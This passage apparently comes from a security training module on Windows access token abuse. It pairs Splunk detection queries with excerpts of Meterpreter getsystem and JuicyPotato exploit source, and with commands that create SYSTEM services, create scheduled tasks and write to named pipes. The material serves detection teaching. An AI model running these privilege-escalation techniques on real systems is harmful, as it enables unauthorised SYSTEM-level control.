  Fsctl = *(_DWORD *)(StackLocation + 0x18);
  switch ( Fsctl )
  {
    case 0x11001Cu:
      FileObject = *(_QWORD *)(StackLocation + 0x30);
      a2 = 0x202;
      if ( **(_WORD **)(FileObject + 0x18) == 0x202 && (*(_BYTE *)(FileObject + 0x20) & 1) != 0 )
      {
        v8 = *(_QWORD *)(FileObject + 0x20);
        v9 = (unsigned __int8)v8 >> 1;
        CCB_base = v8 & 0xFFFFFFFFFFFFFFFCuLL;
        if ( (v9 & 1) != 0 )
        {
          PushLock = CCB_base + 0x40;
          ExAcquirePushLockSharedEx(CCB_base + 0x40, 0, StackLocation, v3);
          ClientContext = *(_QWORD *)(CCB_base + 0x108);
          if ( (unsigned __int64)(ClientContext - 1) > 0xFFFFFFFFFFFFFFFDuLL )
            v13 = 0xC000010D;
          else
            v13 = SeImpersonateClientEx(ClientContext, 0);
          ExReleasePushLockSharedEx(PushLock, 0);
          ClientProcess = v13;
          goto LABEL_15;
        }
        return 0xC00000AF;
      }

  // <SNIP>

```

After `elevate_namedpipe_thread` creates the pipe, [elevate_via_service_namedpipe](https://github.com/rapid7/metasploit-payloads/blob/8125bd425327514455904cf08a16da1115403f20/c/meterpreter/source/extensions/priv/namedpipe.c#L142) creates a service by using `cmd.exe` to write to the pipe. [service_create](https://github.com/rapid7/metasploit-payloads/blob/master/c/meterpreter/source/extensions/priv/namedpipe.c#L204) calls [OpenSCManagerA](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-openscmanagera) and [CreateServiceA](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-createservicea). When `lpServiceStartName` is set to `NULL`, the service runs under the [LocalSystem](https://learn.microsoft.com/en-us/windows/win32/services/localsystem-account) account, which Meterpreter then impersonates.


```c
DWORD elevate_via_service_namedpipe(Remote * remote, Packet * packet)
{

// <SNIP>

		// start the elevator service (if it doesn't start first time we need to create it and then start it).
		if (service_start(cpServiceName) != ERROR_SUCCESS) {
			dprintf("[ELEVATE] service starting failed, attempting to create");
			if (service_create(cpServiceName, cServiceArgs) != ERROR_SUCCESS) {
				BREAK_ON_ERROR("[ELEVATE] elevate_via_service_namedpipe. service_create failed");
			}
			dprintf("[ELEVATE] creation of service succeeded, attempting to start");
			// we don't check a return value for service_start as we expect it to fail as cmd.exe is not
			// a valid service and it will never signal to the service manager that is is a running service.
			service_start(cpServiceName);
		}
    
// <SNIP>
```


# Access Token Abuse Techniques - Detections
---

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">
            Before proceeding, go back to the section <code>"CVE-2024-26229 LPE Kernel Exploit Analysis"</code>, scroll to its bottom, and spawn the <code>ACADEMY-PETA-ACCESSTOKENS</code> target system from there. 
            Once the target is running, return to this section to continue with the material.
        </p>
    </div>
</div>

<u>Within the test VM, we can locate the capture and supporting files at the following paths:</u>

* **splunk.exe**: `C:\Program Files\Splunk\bin\splunk.exe`
* **DuplicateTokenEx.exe (Administrator)**: `C:\Users\Administrator\Desktop\DuplicateTokenEx\DuplicateTokenEx.exe`
* **DuplicateTokenEx.exe (Kevin)**: `C:\Users\Kevin\Desktop\DuplicateTokenEx.exe`
* **ImpersonateLoggedOnUser (Public)**: `C:\Users\Public\ImpersonateLoggedOnUser\ImpersonateLoggedOnUser.exe`

---

By analyzing different access token attack techniques, multiple Splunk detection rules can be designed to cover various attack stages and execution contexts.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">The Splunk daemon can be started using the command <code>"C:\Program Files\Splunk\bin\splunk.exe" start</code>, and its web interface will be available on port <code>8000</code>.
</p>
    </div>
</div>


### Process That Uses Special Privileges

This detection identifies situations in which a process enables special privileges. These privileges are commonly abused by adversaries to steal access tokens from privileged processes or to perform sensitive operations. The following detection query relies on Windows Security [Event 4703](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4703) (A user right was adjusted), which requires the following audit policy to be enabled in `gpedit.msc`:

_**Computer Configuration → Policies → Windows Settings → Security Settings → Advanced Audit Policy Configuration → Audit Policies → Detailed Tracking → Audit Token Right Adjusted**_

```spl
index=main EventCode=4703 SubjectUserSid!="NT AUTHORITY\\SYSTEM"
EnabledPrivilegeList IN (*SeBackupPrivilege*,*SeCreateTokenPrivilege*,*SeDebugPrivilege*,*SeLoadDriverPrivilege*,*SeRestorePrivilege*,*SeTakeOwnershipPrivilege*,*SeTcbPrivilege*)
| eval EnabledPrivilegeList=replace(EnabledPrivilegeList,"\t","")
| table _time, Computer, SubjectUserSid, SubjectLogonId, TargetUserSid, TargetLogonId, EnabledPrivilegeList, ProcessId, ProcessName
```

![Splunk “New Search” for Windows Security EventCode=4703 (privilege adjustments) showing 4 events on DC01.corp.local where CORP\Administrator has privileges enabled—mostly SeDebugPrivilege (processes include ServerManager.exe, DuplicateTokenEx.exe, taskhostw.exe) and one event enabling SeIncreaseQuotaPrivilege, SeMachineAccountPrivilege, and SeSecurityPrivilege.](images/module-334-056.png)<br>

Windows Security [Event 4672](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4672) (Special privileges assigned to new logon) can also be used to identify potential privilege escalation targets, as it records all privileges associated with a logon session.

```spl
index=main EventCode=4672 SubjectUserSid!="NT AUTHORITY\\SYSTEM"
PrivilegeList IN (*SeBackupPrivilege*,*SeCreateTokenPrivilege*,*SeDebugPrivilege*,*SeLoadDriverPrivilege*,*SeRestorePrivilege*,*SeTakeOwnershipPrivilege*,*SeTcbPrivilege*)
| eval PrivilegeList=replace(PrivilegeList,"\t","")
| table _time, Computer, Caller_Domain, Caller_User_Name, SubjectLogonId, PrivilegeList
```

![Splunk “New Search” for Security EventCode=4672 (special privileges assigned) showing 3 events on DC01.corp.local where CORP\Administrator receives high‑privilege rights, including SeSecurityPrivilege, SeTakeOwnershipPrivilege, SeLoadDriverPrivilege, SeBackupPrivilege, SeRestorePrivilege, and SeDebugPrivilege.](images/module-334-057.png)<br>

This behavior can be tested by executing the `DuplicateTokenEx.exe` example.

### Process Accesses SYSTEM Process Memory

The following detection query identifies attempts to steal SYSTEM access tokens by opening a handle to a SYSTEM-owned process. It also relies on [Sysmon Event 10 (ProcessAccess)](https://www.ultimatewindowssecurity.com/securitylog/encyclopedia/event.aspx?eventid=90010).

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational"
EventCode=10 SourceUser!="NT AUTHORITY\\SYSTEM" TargetUser="NT AUTHORITY\\SYSTEM"
| table _time, Computer, SourceUser, SourceImage, SourceProcessId, TargetUser, TargetImage, TargetProcessId, GrantedAccess
```

![Splunk search results for Sysmon EventCode=10 (process access) showing 2 events on DC01.corp.local where CORP\Administrator tools (ImpersonateLoggedOnUser.exe and DuplicateTokenEx.exe) access C:\Windows\System32\winlogon.exe (PID 596) as NT AUTHORITY\SYSTEM, with granted access 0x1400 and 0x1fffff.](images/module-334-058.png)<br>

It is also possible to filter based on the `GrantedAccess` value, whose meanings can be found in the [Microsoft documentation on ACCESS_MASK](https://learn.microsoft.com/en-us/windows/win32/secauthz/access-mask).


As an alternative, process access auditing can also be implemented by using [SACLs](https://learn.microsoft.com/en-us/windows/win32/secauthz/audit-generation) on privileged processes. However, this approach requires reapplying SACLs after each reboot and is therefore less practical than using `Sysmon Event 10`. The following Splunk query returns Windows Security Event ID 4656 entries, which mean "[a handle to a process object was requested](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4656)" and are logged only when the object has an auditing SACL applied and object‑access auditing is enabled:

```spl
index=main source=XmlWinEventLog:Security EventCode=4656 ObjectType=Process
ObjectName="*\\winlogon.exe" SubjectUserName!=*$
| table _time, SubjectUserSid, SubjectLogonId, HandleId, ObjectType, AccessMask, ObjectName, ProcessId, ProcessName
```

![Splunk “New Search” showing a Security EventCode=4656 process‑access event: CORP\Administrator’s DuplicateTokenEx.exe (PID 0x10f8) opens \Device\HarddiskVolume3\Windows\System32\winlogon.exe with AccessMask 0x1fffff at 2024‑08‑26 07:03:35.](images/module-334-063.png)<br>

This detection rule can be tested by executing `DuplicateTokenEx.exe`, whose behavior was examined in the `Process Access Tokens – T1134` section.

### Access Token Abuse API Calls

Some operations, such as token duplication or thread token manipulation, do not generate standard security events. In such cases, monitoring the execution of relevant Windows API calls becomes necessary.

#### Token Duplication APIs

In the case of the [DuplicateToken](https://learn.microsoft.com/en-us/windows/win32/api/securitybaseapi/nf-securitybaseapi-duplicatetoken) API, it internally invokes [DuplicateTokenEx](https://learn.microsoft.com/en-us/windows/win32/api/securitybaseapi/nf-securitybaseapi-duplicatetokenex), which in turn triggers the [NtDuplicateToken](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntifs/nf-ntifs-ntduplicatetoken) system call.

![Diagram showing call chain: DuplicateToken → DuplicateTokenEx → NtDuplicateToken.](images/module-334-062.png)<br>

#### Process Creation Using a Token

The [CreateProcessWithTokenW](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createprocesswithtokenw) API calls `CreateProcessWithLogonCommonW`, which then performs an RPC call to the `ISecLogon` interface exposed by `seclogon.dll` and implemented by the Secondary Logon service hosted in `svchost.exe`. This RPC request is handled by the service, which proceeds by invoking `CreateProcessAsUserW`, ultimately leading to the internal `CreateProcessInternalW` routine responsible for process creation.

![Diagram of process-creation call chain: CreateProcessWithTokenW → CreateProcessWithLogonCommonW (RPC to seclogon) → CreateProcessAsUserW → CreateProcessInternalW.](images/module-334-061.png)<br>

#### Impersonation APIs

The [ImpersonateLoggedOnUser](https://learn.microsoft.com/en-us/windows/win32/api/securitybaseapi/nf-securitybaseapi-impersonateloggedonuser) function triggers two system calls: `NtDuplicateToken`, which duplicates the access token, and `NtSetInformationThread`, which assigns the duplicated token to the calling thread to enable impersonation.

![Diagram showing ImpersonateLoggedOnUser branching to two calls: NtDuplicateToken and NtSetInformationThread.](images/module-334-060.png)<br>

[ImpersonateNamedPipeClient](https://learn.microsoft.com/en-us/windows/win32/api/namedpipeapi/nf-namedpipeapi-impersonatenamedpipeclient) calls [SeImpersonateClientEx](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntifs/nf-ntifs-seimpersonateclientex) on the kernel side, which in turn calls `PsImpersonateClient`.

![Diagram showing call chain: ImpersonateNamedPipeClient → SeImpersonateClientEx → PsImpersonateClient.](images/module-334-059.png)<br>

### Non-SYSTEM Process Launches a SYSTEM Process

The following query identifies cases in which a non-SYSTEM process spawns a new process running under the SYSTEM security context, which is a common indicator of privilege escalation.

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational"
EventCode=1 user=SYSTEM ParentUser!="NT AUTHORITY\\SYSTEM"
| table _time, host, user, process, process_id, ParentUser, parent_process_name, parent_process_id
```

<!-- ![image](images/module-334-066.png)<br> -->

This detection query can also be tested by running the `DuplicateTokenEx.exe` example.

### SYSTEM Process Creation Detection

Rather than stealing an existing access token, adversaries may create a malicious service or scheduled task configured to run as SYSTEM. Monitoring the creation of these objects is therefore critical. `System Event 7045` indicates that a service was installed.

![Event Viewer “Service Control Manager” Event 7045: a service SystemService was installed to run cmd.exe /c echo 1234 > \\.\pipe\Impersonation as LocalSystem (demand start) on DC01.corp.local.](images/module-334-065.png)<br>

[Security Event 4698](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4698) indicates that a scheduled task was created.

![Windows Security Auditing Event 4698 showing XML for a new scheduled task (enabled, on‑demand) whose action runs C:\Windows\System32\cmd.exe; logged on DC01.corp.local (Audit Success).](images/module-334-064.png)<br>

For testing purposes, a SYSTEM-level scheduled task can be created by using `schtasks` as follows:

```shell
C:\> schtasks.exe /create /tn SystemTask /tr C:\Windows\System32\cmd.exe /sc once /st 00:00 /ru System
```

A SYSTEM service can be created by executing the following command:

```shell
C:\> sc create SystemService type=own start=demand binPath="cmd.exe /c echo 1234 > \\.\pipe\Impersonation" DisplayName="SystemService" error=ignore
```

### Process with Different Logon IDs Accessing an Auditable Object

By correlating process creation events with audited object access events, it is possible to identify processes associated with multiple `LogonId` values. This behavior can indicate token impersonation. Note that known service accounts should be excluded to minimize false positives.

```spl
index=main source=XmlWinEventLog:Security EventCode=4688 OR EventCode=4663 OR EventCode=4656
| stats values(EventCode) as EventCodes,
dc(SubjectLogonId) as dc,
values(SubjectUserName) as SubjectUserName,
values(SubjectLogonId) as SubjectLogonId,
values(ObjectName) as ObjectName by process_id, process
| where dc > 1
```

![Splunk “New Search” aggregating Security EventCodes 4688/4663/4656 by process_id/process; results include ImpersonateLoggedOnUser.exe (user Administrator, object \REGISTRY\MACHINE\SECURITY) and WmiPrvSE.exe (user DC01$, objects include LSA registry keys and device paths).](images/module-334-067.png)<br>

This behavior and its detection queries can be tested by using `ImpersonateLoggedOnUser.exe`.


### Named Pipe SYSTEM Impersonation

The following detection query correlates [Sysmon Event 17 (Named Pipe creation)](https://www.ultimatewindowssecurity.com/securitylog/encyclopedia/event.aspx?eventid=90017) and [Sysmon Event 18 (Named Pipe connection)](https://www.ultimatewindowssecurity.com/securitylog/encyclopedia/event.aspx?eventid=90018) to identify named pipe impersonation attacks, such as those performed by Meterpreter's [getsystem](https://docs.rapid7.com/metasploit/meterpreter-getsystem/) technique.

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational"
(EventCode=17 AND User!="NT AUTHORITY\\SYSTEM") OR (EventCode=18 AND User="NT AUTHORITY\\SYSTEM")
| stats dc(EventType) as dc,
values(EventType) as EventType,
values(eval(if(EventType=="CreatePipe",Image,null()))) as NamedPipeServer,
values(eval(if(EventType=="CreatePipe",User,null()))) as NamedPipeServerUser,
values(eval(if(EventType=="ConnectPipe",Image,null()))) as NamedPipeClient,
values(eval(if(EventType=="ConnectPipe",User,null()))) as NamedPipeClientUser
by PipeName
| where dc > 1
```

![Splunk “New Search” aggregates Sysmon named‑pipe events (EventCode 17/18) and shows one pipe \afqqjr with two event types (CreatePipe, ConnectPipe): server C:\Users\Administrator\Downloads\meterpreter.exe (user CORP\Administrator) and client C:\Windows\System32\cmd.exe (user NT AUTHORITY\SYSTEM).](images/module-334-068.png)<br>

This behavior can be tested by executing a Meterpreter payload and running the `getsystem` technique.

---

### CMD Write to a Named Pipe

To successfully impersonate a client, a named pipe server requires the client to perform a write operation to initialize the client security context. This detection identifies cases in which `cmd.exe` is used to write to a named pipe via the `echo` command and output redirection.

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational"
EventCode=1 process_name="cmd.exe" AND process="* echo *" process="* \\\\.\\pipe\\*"
| table _time, host, user, process, process_id, ParentUser, parent_process_name, parent_process_id
```

![Splunk “New Search” (Sysmon EventCode=1) shows 2 events on host DC01 where user Administrator runs C:\Windows\System32\cmd.exe /c echo 1234 > \\.\pipe\Impersonation and \\.\pipe\Impersonation2; both are spawned by powershell.exe (ParentUser CORP\Administrator).](images/module-334-069.png)<br>

A simple named pipe server can be created by using the following PowerShell command:

```powershell
PS C:\> $p=New-Object IO.Pipes.NamedPipeServerStream Impersonation; $p.WaitForConnection(); (New-Object IO.StreamReader $p).ReadLine()
```

In order to trigger the detection query, we can append data to the named pipe by using the following command, which writes the string `1234` to the named pipe `\\.\pipe\Impersonation`:

```powershell
PS C:\> Start-Process cmd.exe -ArgumentList '/c echo 1234 > \\.\pipe\Impersonation'
```


# SeImpersonatePrivilege & COM Marshaling - T1134
---

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's RDP into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

<u>Within the test VM, we can locate the capture and supporting files at the following paths:</u>

- **RemoteCOMActivation.pcapng**: `C:\Users\Administrator\Desktop\Network Dumps\RemoteCOMActivation.pcapng`

---

`SeImpersonatePrivilege`, also known as "Impersonate a client after authentication", is a special privilege that allows a process to impersonate a client security context. By default, members of the local Administrators group are granted `SeImpersonatePrivilege`, which makes privilege escalation straightforward when a local administrator account is available by using APIs such as `ImpersonateLoggedOnUser` or `ImpersonateNamedPipeClient`.

![Process Hacker “cmd.exe (3100) Properties” on the Token tab showing user DESKTOP-ALFBT6F\Kevin, Elevated: Yes (virtualization not allowed), with privileges listed and SeImpersonatePrivilege Default Enabled.](images/module-334-071.png)<br>

However, other components also possess `SeImpersonatePrivilege`:

* Services started by the Service Control Manager
* Component Object Model (COM) servers launched by the COM infrastructure and configured to run under a specific account

Because many services started by the Service Control Manager run under accounts that hold `SeImpersonatePrivilege`, they can be targeted by adversaries through a set of privilege escalation techniques commonly referred to as "Potato" exploits, such as [Rotten Potato](https://github.com/foxglovesec/RottenPotato), [Juicy Potato](https://github.com/ohpe/juicy-potato), and [Sweet Potato](https://github.com/CCob/SweetPotato). The core concept behind these techniques is to <u>coerce the `SYSTEM` account into authenticating to a target service and then impersonate that security context</u>.

---

## COM Marshaling - T1134

[Component Object Model (COM)](https://learn.microsoft.com/en-us/windows/win32/com/component-object-model--com--portal) is designed to allow clients to interact transparently with objects, regardless of whether those objects run in the same process, on the same system, or on a remote system. When a COM object in one process needs to communicate with an object in another process, [marshaling](https://devblogs.microsoft.com/oldnewthing/20151020-00/?p=91321) is required. Marshaling consists of packaging method parameters, return values, and related metadata into a standardized format suitable for transmission. On the receiving side, this data is unmarshaled to reconstruct the original call or data structures.

In COM, marshaling is typically handled by [proxy](https://learn.microsoft.com/en-us/windows/win32/winauto/what-are-proxy-objects) and [stub](https://learn.microsoft.com/en-us/windows/win32/com/stub) objects:

* **Proxy**: Represents the remote object in the client context. When a client invokes a method on the proxy, the proxy marshals the call and forwards it to the stub in the server context.
* **Stub**: Receives the marshaled data from the proxy, unmarshals it, and invokes the corresponding method on the actual object.

![Diagram of COM communication: a client process (code → COM proxy) sends calls over ALPC/RPC to a COM server (COM stub ↔ COM object).](images/module-334-070.png)<br>

Before examining marshaling in detail, it is important to understand how local and remote COM objects are created. The most common way to instantiate a COM object is by calling the [`CoCreateInstance`](https://learn.microsoft.com/en-us/windows/win32/api/combaseapi/nf-combaseapi-cocreateinstance) API. 

```c
HRESULT CoCreateInstance(
  [in]  REFCLSID  rclsid,
  [in]  LPUNKNOWN pUnkOuter,
  [in]  DWORD     dwClsContext,
  [in]  REFIID    riid,
  [out] LPVOID    *ppv
);
```

Internally, `CoCreateInstance` invokes `CoGetClassObject` to obtain an [`IClassFactory`](https://learn.microsoft.com/en-us/windows/win32/api/unknwn/nn-unknwn-iclassfactory) interface for the requested COM class, identified by its CLSID, and then calls [`IClassFactory::CreateInstance`](https://learn.microsoft.com/en-us/windows/win32/api/unknwn/nf-unknwn-iclassfactory-createinstance) to create the object.

Remote COM objects can be instantiated using `CoCreateInstanceEx`.

```c
HRESULT CoCreateInstanceEx(
  [in]      REFCLSID     Clsid,
  [in]      IUnknown     *punkOuter,
  [in]      DWORD        dwClsCtx,
  [in]      COSERVERINFO *pServerInfo,
  [in]      DWORD        dwCount,
  [in, out] MULTI_QI     *pResults
);
```

* `Clsid`: the CLSID of the COM class to instantiate  
* `punkOuter`: if non-NULL, specifies that the object is created as part of an aggregate  
* `dwClsCtx`: specifies the execution context, which is `CLSCTX_REMOTE_SERVER` for remote activation  
* `pServerInfo`: contains addressing and authentication information for the target system  
* `dwCount`: the number of entries in `pResults`  
* `pResults`: contains the requested interface identifiers, their locations, and the results of the `QueryInterface` calls  

To create a remote COM object, `CoCreateInstanceEx` sends a `RemoteCreateInstance` RPC request to the remote object resolver through the `ISystemActivator` interface. `RemoteCreateInstance` uses the `InstantiationInfo` structure to store the target CLSID and interface identifiers.

![Wireshark capture showing DCOM/RPC ISystemActivator RemoteCreateInstance traffic between 192.168.127.132 and 192.168.127.185, with packet details highlighting instantiated CLSID {4991d34b-80a1-4291-83b6-3328366b9097} and requested interface IBackgroundCopyManager {5ce34c0d-0dc9-4c1f-897c-daa1b78cee7c}.](images/module-334-077.png)<br>

The remote object resolver validates client permissions and creates an object exporter that can be accessed through RPC. An Object Exporter is a logical container in which COM objects are created, invoked, and released. After the exporter is created, the object resolver calls `IClassFactory::CreateInstance` to instantiate the object within that exporter and returns marshaled object reference data to the client. This data contains all information required to establish an RPC binding to the object. The COM runtime generates an `OBJREF` structure to marshal this object reference information. This can be viewed in the PCAP file `RemoteCOMActivation.pcapng`.

![Wireshark view of a DCOM/RPC ISystemActivator RemoteCreateInstance response between 192.168.127.185 and 192.168.127.132, with packet details highlighting an OBJREF for IBackgroundCopyManager (BITS) {5ce34c0d-0dc9-4c1f-897c-daa1b78cee7c} including OXID/OID/IPID values.](images/module-334-076.png)<br>

The `OBJREF` structure, most commonly `OBJREF_STANDARD`, contains the following fields:

* `Signature`: must be set to `0x574f454d` (MEOW)  
* `Flags`: specify the object reference format  
* `Interface ID (IID)`: the IID for which the `OBJREF` was marshaled  
* Object reference data  

The object reference data stored in `OBJREF_STANDARD` includes:

* `Flags`: indicate whether the client must perform garbage collection pinging for the object identifier (OID)  
* `cPublicRefs`: the number of public references held by the server object  
* `Object Exporter ID (OXID)`: a unique identifier for an object exporter within an object server  
* `Object ID (OID)`: a unique identifier for an object within an object server  
* `Interface Pointer ID (IPID)`: a unique identifier for an interface exposed by an object within an exporter  

![Diagram of a DCOM OBJREF structure: header fields Signature (MEOW), Flags (OBJREF type), IID, and Object Reference; expands OBJREF_STANDARD into STDOBJREF fields (Flags, cPublicRefs, OXID, OID, IPID) plus DUALSTRINGARRAY ResolverAddress.](images/module-334-075.png)<br>


`ResolverAddress` is represented by a `DUALSTRINGARRAY` structure, which contains string bindings and security bindings for the object resolver, also known as the OXID Resolver, on the server.

![Wireshark DCOM OBJREF_STANDARD details showing IBackgroundCopyManager with OXID/OID/IPID and a ResolverAddress listing NCACN_IP_TCP network addresses “DC01” and “192.168.127.185” (highlighted).](images/module-334-074.png)<br>

When an object is activated remotely through `CoCreateInstanceEx`, the `RemoteCreateInstance` response also returns RPC binding information for the object exporter.

![Wireshark DCOM/RPC object reference details highlighting StringBinding entries (NCACN_IP_TCP) with NetworkAddr “DC01” and “192.168.127.185” (security bindings show principal NT AUTHORITY\SYSTEM).](images/module-334-073.png)<br>

If a client that has obtained an `OBJREF` through an external or indirect mechanism needs to resolve the RPC endpoint of the object exporter, it performs the following steps:

* The client extracts the `ResolverAddress` string binding from `OBJREF_STANDARD` and invokes `IObjectExporter::ServerAlive` or `IObjectExporter::ServerAlive2` to verify resolver availability and supported protocols.  
* The client extracts the OXID from the `OBJREF` and invokes `IObjectExporter::ResolveOxid` or `IObjectExporter::ResolveOxid2` to retrieve the RPC binding information for the object exporter.  

Using the retrieved RPC binding information, the client establishes a connection to the RPC endpoint and accesses the COM object interfaces. OXID resolution and interface communication are performed over MSRPC, typically over ALPC for local connections or over TCP for remote connections. When TCP is used, the client authenticates using NTLM or Kerberos, depending on the security bindings present in the `OBJREF`.

![Wireshark packet list showing DCE/RPC traffic between 192.168.127.132 and 192.168.127.185: binds and RemoteCreateInstance calls for IOXIDResolver, ISystemActivator, and IBackgroundCopyManager, with Kerberos TGS‑REQ/TGS‑REP exchanges highlighted.](images/module-334-072.png)<br>

So far, only COM object creation has been discussed, but many COM objects also require explicit initialization. COM provides several standard initialization interfaces, such as `IPersistFile`. If a COM object implements `IPersistFile`, it can persist its state to a file and later restore it. The `CoGetInstanceFromFile` function can be used to create a new object and initialize it from a file by calling `IPersistFile::Load`.

```c
HRESULT CoGetInstanceFromFile(
  [in, optional] COSERVERINFO *pServerInfo,
  [in, optional] CLSID        *pClsid,
  [in, optional] IUnknown     *punkOuter,
  [in]           DWORD        dwClsCtx,
  [in]           DWORD        grfMode,
  [in]           OLECHAR      *pwszName,
  [in]           DWORD        dwCount,
  [in, out]      MULTI_QI     *pResults
);
```

In addition to flat files, COM objects can persist state using structured storage through the `IPersistStorage` and `IPersistStream` interfaces. Structured storage organizes multiple objects within a single compound file composed of storage and stream objects. A common example is OLE compound documents, such as Microsoft Office 97–2003 file formats.

The `CoGetInstanceFromIStorage` function can be used to create a new object and initialize it from a storage object by using the object’s storage-based persistence interfaces (such as `IPersistStorage` or `IPersistStream`). Its parameters closely resemble those of `CoCreateInstanceEx`, with the addition of a pointer to an `IStorage` object.

```c
HRESULT CoGetInstanceFromIStorage(
  [in, optional] COSERVERINFO *pServerInfo,
  [in, optional] CLSID        *pClsid,
  [in, optional] IUnknown     *punkOuter,
  [in]           DWORD        dwClsCtx,
  [in]           IStorage     *pstg,
  [in]           DWORD        dwCount,
  [in, out]      MULTI_QI     *pResults
);
```

When `CoGetInstanceFromIStorage` is invoked remotely, COM must also marshal the storage object information. Although COM provides an internal implementation of the `IMarshal` interface to marshal objects by default, it is possible to implement a custom `IMarshal` interface to fully control how interface pointers are marshaled. The ability to invoke `CoGetInstanceFromIStorage` and force a privileged COM server to unmarshal a crafted `OBJREF`, where the `IStorage` object is marshaled using a custom `IMarshal::MarshalInterface` implementation, forms the foundation of classical Potato privilege escalation exploits (such as Rotten Potato, Juicy Potato, and Sweet Potato).


# JuicyPotato

---

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">Scroll to the bottom of the previous section and click on <code>Click here to spawn the target system!</code>. Then establish an RDP session to the Target IP using the provided credentials. Most of the actions and commands covered from this point to the end of this section can be reproduced directly on the target system, allowing for a deeper and more practical understanding of the concepts discussed.</p>
    </div>
</div>

<u>Within the test virtual machine, the compiled sample binary and related tools can be found at the following locations:</u>

* **JuicyPotato.exe**: `C:\Users\Administrator\Desktop\Executables\JuicyPotato.exe`
* **PsExec64.exe**: `C:\Users\Administrator\Desktop\PSTools\PsExec64.exe`
* **juicypotato_exploit.pcapng**: `C:\Users\Administrator\Desktop\Network Dumps\juicypotato_exploit.pcapng`


---

Let us examine the following [Juicy Potato implementation](https://github.com/ohpe/juicy-potato/blob/master/JuicyPotato/JuicyPotato/JuicyPotato.cpp). The exploitation logic is primarily implemented in the [`Juicy`](https://github.com/ohpe/juicy-potato/blob/master/JuicyPotato/JuicyPotato/JuicyPotato.cpp#L632) function. This function first creates an instance of the `PotatoAPI` class and invokes the [`startCOMListenerThread`](https://github.com/ohpe/juicy-potato/blob/master/JuicyPotato/JuicyPotato/JuicyPotato.cpp#L111) and [`startRPCConnectionThread`](https://github.com/ohpe/juicy-potato/blob/master/JuicyPotato/JuicyPotato/JuicyPotato.cpp#L105C18-L105C42) methods. It then calls the [`triggerDCOM`](https://github.com/ohpe/juicy-potato/blob/master/JuicyPotato/JuicyPotato/JuicyPotato.cpp#L645) method.

```cpp
int Juicy(wchar_t *clsid, BOOL brute)
{
	PotatoAPI* test = new PotatoAPI();
	test->startCOMListenerThread();

	if (clsid != NULL)
		olestr = clsid;

	if (!TEST_mode)
		printf("Testing %S %S\n", olestr, g_port);


	test->startRPCConnectionThread();
	test->triggerDCOM();

// <SNIP>
```

Each method plays a specific role in the exploitation chain. The `TriggerDCOM` function begins by creating and initializing a custom storage object implemented as [`IStorageTrigger`](https://github.com/ohpe/juicy-potato/blob/master/JuicyPotato/JuicyPotato/JuicyPotato.cpp#L200).

```cpp
int PotatoAPI::triggerDCOM(void)
{
	CoInitialize(nullptr);

	//Create IStorage object
	IStorage *stg = NULL;
	ILockBytes *lb = NULL;
	HRESULT res;

	res = CreateILockBytesOnHGlobal(NULL, true, &lb);
	res = StgCreateDocfileOnILockBytes(lb, STGM_CREATE | STGM_READWRITE | STGM_SHARE_EXCLUSIVE, 0, &stg);

	//Initialze IStorageTrigger object
	IStorageTrigger* t = new IStorageTrigger(stg);

// <SNIP>
```



The custom [`MarshalInterface`](https://github.com/ohpe/juicy-potato/blob/master/JuicyPotato/JuicyPotato/IStorageTrigger.cpp#L32) implementation in `IStorageTrigger` crafts a malicious [`OBJREF`](https://en.wikipedia.org/wiki/OBJREF) structure in which the OXID Resolver string binding points to an arbitrary IP address and TCP port.

```cpp
HRESULT IStorageTrigger::MarshalInterface(IStream *pStm, const IID &riid, void *pv, DWORD dwDestContext, void *pvDestContext, DWORD mshlflags) {
	// Marshalling Port & Ip address of COM Server

	short sec_len = 8;
	int port_len = strlen(dcom_port);
	char *ipaddr = dcom_ip;
	unsigned short str_bindlen = ((strlen(ipaddr) + port_len + 2) * 2) + 6;
	unsigned short total_length = (str_bindlen + sec_len) / 2;
	unsigned char sec_offset = str_bindlen / 2;
	port_len = port_len * 2;
	byte data_0[] = {
		0x4d,0x45,0x4f,0x57,0x01,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0xc0,0x00,0x00,0x00,0x00,0x00,0x00,0x46,0x00,0x00,0x00,0x00,0x01,0x00,0x00,0x00,0xcc,0x96,0xec,0x06,0x4a,0xd8,0x03,0x07,0xac,0x31,0xce,0x9c,0x02,0x9d,0x53,0x00,0x9f,0x93,0x2c,0x04,
		0xcd,0x54,0xd4,0xef,0x4b,0xbd,0x1c,0x3b,0xae,0x97,0x21,0x45
	};

	byte *dataip;
	int len = strlen(ipaddr) * 2;
	dataip = (byte *)malloc(len);
	for (int i = 0; i < len; i++)
	{
		if (i % 2)
			dataip[i] = *ipaddr++;
		else
			dataip[i] = 0;
	}

	byte data_4[] = { 0x00,0x5d, 0x00, 0x00, 0x00, 0x00, 0x00, 0x0a, 0x00, 0xff,
		0xff, 0x00, 0x00, 0x00, 0x00
	};

// <SNIP>
```



